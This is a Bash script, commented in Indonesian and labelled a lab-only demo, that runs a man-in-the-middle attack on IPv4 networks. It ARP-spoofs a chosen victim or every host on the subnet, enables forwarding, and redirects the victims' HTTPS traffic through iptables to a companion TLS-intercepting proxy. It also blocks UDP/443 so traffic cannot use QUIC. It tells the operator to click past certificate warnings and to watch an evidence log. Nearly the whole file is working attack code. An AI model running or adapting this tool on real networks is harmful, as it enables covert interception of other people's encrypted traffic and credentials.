#!/usr/bin/env bash
# demo_public.sh -- MITM demo (IPv4) — Kali, LAB ONLY
#
# IPv4: ARP spoof  + iptables  REDIRECT
#
# Pakai:
#   sudo ./demo_public.sh <IP_KORBAN|all|none> <HOST> [IFACE] [opsi]
#
# Opsi:
#   --exclude ip1,ip2       host yang tidak dibelokkan
#   --upstream-family F     auto|inet (default inet; pakai inet di jaringan NAT64)
#   --port N                port proxy (default 8080)
#   --redirect-all          redirect SEMUA tcp/443 dari korban (tak perlu daftar IP;
#                           wajib untuk Cloudflare/multi-IP atau DoH)
#
# Contoh:
#   sudo ./demo_public.sh 192.168.1.2 target.com
#   sudo ./demo_public.sh all target.com eth0 --exclude 192.168.1.9
#
# Prasyarat: arpspoof (dsniff), python3, openssl.
set -u

TAG="mitm-demo"; PORT=8080; EXCLUDE=""; UP_FAMILY="inet"
DIR="$(cd "$(dirname "$0")" && pwd)"

# kumpulkan argumen posisi dulu, supaya flag boleh di posisi mana pun
POS=(); SKIPNEXT=0
for a in "$@"; do
  if [ "$SKIPNEXT" = "1" ]; then SKIPNEXT=0; continue; fi
  case "$a" in
    --victim-v6|--gw-v6|--exclude|--upstream-family|--port) SKIPNEXT=1 ;;
    --*) ;;
    *) POS+=("$a") ;;
  esac
done
VICTIM="${POS[0]:-}"; HOST="${POS[1]:-}"; IFACE="${POS[2]:-eth0}"

while [ $# -gt 0 ]; do
  case "$1" in
    --redirect-all) REDIR_ALL=1; shift ;;
    --exclude) EXCLUDE="${2:-}"; shift 2 ;;
    --exclude=*) EXCLUDE="${1#*=}"; shift ;;
    --upstream-family) UP_FAMILY="${2:-inet}"; shift 2 ;;
    --port) PORT="${2:-8080}"; shift 2 ;;
    *) shift ;;
  esac
done

if [ -z "$VICTIM" ] || [ -z "$HOST" ]; then
  sed -n '2,25p' "$0" | sed 's/^# \{0,1\}//'
  exit 1
fi
[ "$(id -u)" = "0" ] || { echo "[!] harus root" >&2; exit 1; }
command -v python3 >/dev/null || { echo "[!] python3 tidak ada" >&2; exit 1; }

purge_tag() {   # hapus semua rule bertanda $TAG (2 cara, 3 pass)
  local bin="$1" chain table n pass
  for pass in 1 2 3; do
    for chain in PREROUTING FORWARD; do
      if [ "$chain" = "PREROUTING" ]; then table=nat; else table=filter; fi
      # cara 1: spesifikasi lengkap dari -S
      for n in $($bin -t "$table" -S "$chain" 2>/dev/null                  | grep -n -F -- "$TAG" | cut -d: -f1 | sort -rn); do
        $bin -t "$table" -D "$chain" "$n" 2>/dev/null
      done
      # cara 2: format tampilan "/* tag */" dari -L --line-numbers
      for n in $($bin -t "$table" -L "$chain" -n --line-numbers 2>/dev/null                  | awk -v t="$TAG" 'index($0,t) && $1 ~ /^[0-9]+$/ {print $1}' | sort -rn); do
        $bin -t "$table" -D "$chain" "$n" 2>/dev/null
      done
    done
  done
}

# ---------- resolve target ----------
V4=()
if [ "$VICTIM" != "none" ]; then
  mapfile -t V4 < <(getent ahostsv4 "$HOST" | awk '{print $1}' | sort -u)
  [ "${#V4[@]}" -gt 0 ] || { echo "[!] gagal resolve $HOST" >&2; exit 1; }
  echo "[*] $HOST -> IPv4: ${V4[*]}"
fi

# ---------- interface & next-hop ----------
REF="${V4[0]:-}"
VIA=""
if [ -n "$REF" ]; then
  [ -n "$IFACE" ] || IFACE=$(ip -o route get "$REF" | sed -n 's/.* dev \([^ ]*\).*/\1/p' | head -1)
  VIA=$(ip -o route get "$REF" | sed -n 's/.* via \([0-9.]*\).*/\1/p' | head -1)
fi
[ -n "$IFACE" ] || { echo "[!] interface tidak diketahui; isi argumen IFACE" >&2; exit 1; }
if [ -n "$VIA" ]; then HOP="$VIA"; HOPMODE="gateway (target di luar subnet)"
else HOP="${REF:-$IFACE}"; HOPMODE="target (satu subnet)"; fi
MY_MAC=$(cat "/sys/class/net/$IFACE/address")

# ---------- mode korban (IPv4) ----------
SRC=""
if [ "$VICTIM" != "none" ]; then
  if [ "$VICTIM" = "all" ] || [ "$VICTIM" = "ALL" ]; then
    ADDR=$(ip -o -4 addr show dev "$IFACE" | awk '{print $4; exit}')
    SRC=$(python3 -c "import ipaddress,sys;print(ipaddress.ip_network(sys.argv[1],strict=False))" "$ADDR")
    echo; echo "  MODE ALL IPv4: semua host di $SRC"
    read -r -p "  lanjut? ketik 'ya': " ans
    [ "$ans" = "ya" ] || { echo "[*] dibatalkan"; exit 1; }
  else
    SRC="$VICTIM"
  fi
fi

# ---------- bersihkan sisa (hanya rule bertanda TAG; jangan flush tabel) ----------
pkill -f "mitm_proxy.py --listen" 2>/dev/null || true
purge_tag iptables

# ---------- cert ----------
cd "$DIR" || exit 1
REDIR_ALL=${REDIR_ALL:-0}
rm -f proxy.crt proxy.key
python3 mitm_proxy.py --make-cert --target "$HOST:443" >/dev/null
echo "[*] cert dibuat untuk $HOST"

FWD4_OLD=$(cat /proc/sys/net/ipv4/ip_forward)

CLEANED=0
cleanup() {
  [ "$CLEANED" = "1" ] && return 0
  CLEANED=1
  echo; echo "[*] membersihkan..."
  purge_tag iptables
  [ -n "${SPOOF_PID:-}" ] && kill "$SPOOF_PID" 2>/dev/null
  [ -n "${PROXY_PID:-}" ] && kill "$PROXY_PID" 2>/dev/null
  if [ "${#V4[@]}" -gt 0 ]; then
    for ip in "${V4[@]}"; do
      [ -n "$SRC" ] && iptables -t nat -D PREROUTING -i "$IFACE" -s "$SRC" -d "$ip" -p tcp --dport 443 -j REDIRECT --to-ports "$PORT" 2>/dev/null
      [ -n "$SRC" ] && iptables -D FORWARD -s "$SRC" -d "$ip" -p udp --dport 443 -j REJECT 2>/dev/null
    done
  fi
  if [ -n "$SRC" ]; then
    iptables -t nat -D PREROUTING -i "$IFACE" -s "$SRC" -p tcp --dport 443 -j REDIRECT --to-ports "$PORT" 2>/dev/null
    iptables -D FORWARD -s "$SRC" -p udp --dport 443 -j REJECT 2>/dev/null
    iptables -D FORWARD -s "$SRC" -j ACCEPT 2>/dev/null
    iptables -D FORWARD -d "$SRC" -j ACCEPT 2>/dev/null
  fi
  echo "$FWD4_OLD" > /proc/sys/net/ipv4/ip_forward
  left=$(iptables -t nat -S PREROUTING 2>/dev/null | grep -c -F -- "$TAG")
  if [ "${left:-0}" -gt 0 ]; then
    echo "[!] masih ada $left rule nat bertanda $TAG"
    echo "    cek: sudo iptables -t nat -L PREROUTING --line-numbers"
  fi
  echo "[*] selesai."
}
trap cleanup EXIT INT TERM

# ---------- forwarding ----------
echo 1 > /proc/sys/net/ipv4/ip_forward

# ---------- exclude ----------
if [ -n "$EXCLUDE" ]; then
  IFS=',' read -ra EXS <<< "$EXCLUDE"
  for ex in "${EXS[@]}"; do
    if [ "$REDIR_ALL" = "1" ]; then
      iptables -t nat -I PREROUTING 1 -i "$IFACE" -s "$SRC" -d "$ex" -p tcp --dport 443 -m comment --comment "$TAG" -j RETURN 2>/dev/null
    else
      for ip in "${V4[@]:-}"; do
        iptables -t nat -I PREROUTING 1 -s "$ex" -d "$ip" -p tcp --dport 443 -m comment --comment "$TAG" -j RETURN 2>/dev/null
      done
    fi
    echo "[*] kecualikan: $ex"
  done
fi

# ---------- rules IPv4 ----------
if [ -n "$SRC" ]; then
  # Docker/libvirt sering set policy FORWARD=DROP -> izinkan trafik korban
  iptables -I FORWARD 1 -s "$SRC" -m comment --comment "$TAG" -j ACCEPT
  iptables -I FORWARD 2 -d "$SRC" -m comment --comment "$TAG" -j ACCEPT
  echo "[*] FORWARD ACCEPT untuk $SRC (mengatasi policy DROP dari Docker)"
  if [ "$REDIR_ALL" = "1" ]; then
    iptables -t nat -A PREROUTING -i "$IFACE" -s "$SRC" -p tcp --dport 443 -m comment --comment "$TAG" -j REDIRECT --to-ports "$PORT"
    iptables -I FORWARD 1 -s "$SRC" -p udp --dport 443 -m comment --comment "$TAG" -j REJECT
    echo "[*] v4 rule: $SRC -> SEMUA tujuan (tcp/443 redirect, udp/443 blok)"
    echo "    (mode redirect-all: aman untuk Cloudflare/multi-IP, tapi semua HTTPS korban lewat proxy)"
  else
    for ip in "${V4[@]}"; do
      iptables -t nat -A PREROUTING -i "$IFACE" -s "$SRC" -d "$ip" -p tcp --dport 443 -m comment --comment "$TAG" -j REDIRECT --to-ports "$PORT"
      iptables -I FORWARD 1 -s "$SRC" -d "$ip" -p udp --dport 443 -m comment --comment "$TAG" -j REJECT
      echo "[*] v4 rule: $SRC -> $ip (tcp/443 redirect, udp/443 blok)"
    done
  fi
fi

# ---------- poison ----------
if [ -n "$SRC" ]; then
  command -v arpspoof >/dev/null || { echo "[!] arpspoof tidak ada: apt install dsniff" >&2; exit 1; }
  if [ "$VICTIM" = "all" ] || [ "$VICTIM" = "ALL" ]; then
    arpspoof -i "$IFACE" "$HOP" >/dev/null 2>&1 &
  else
    arpspoof -i "$IFACE" -t "$VICTIM" "$HOP" >/dev/null 2>&1 &
  fi
  SPOOF_PID=$!
  echo "[*] arpspoof PID $SPOOF_PID"
fi

# ---------- proxy ----------
LISTEN="0.0.0.0:$PORT"
python3 mitm_proxy.py --listen "$LISTEN" --target "$HOST:443" \
        --upstream-family "$UP_FAMILY" &
PROXY_PID=$!
echo "[*] proxy PID $PROXY_PID  (listen $LISTEN, upstream $UP_FAMILY)"
echo
echo "=============================================================="
[ -n "$SRC" ] && echo " Cek IPv4 : arp -a | findstr $HOP        (harus $MY_MAC)"
echo " Buka     : https://$HOST/  -> Advanced -> Proceed"
echo " Pantau   : tail -f $DIR/mitm_evidence.log"
echo "=============================================================="
echo

wait "$PROXY_PID"
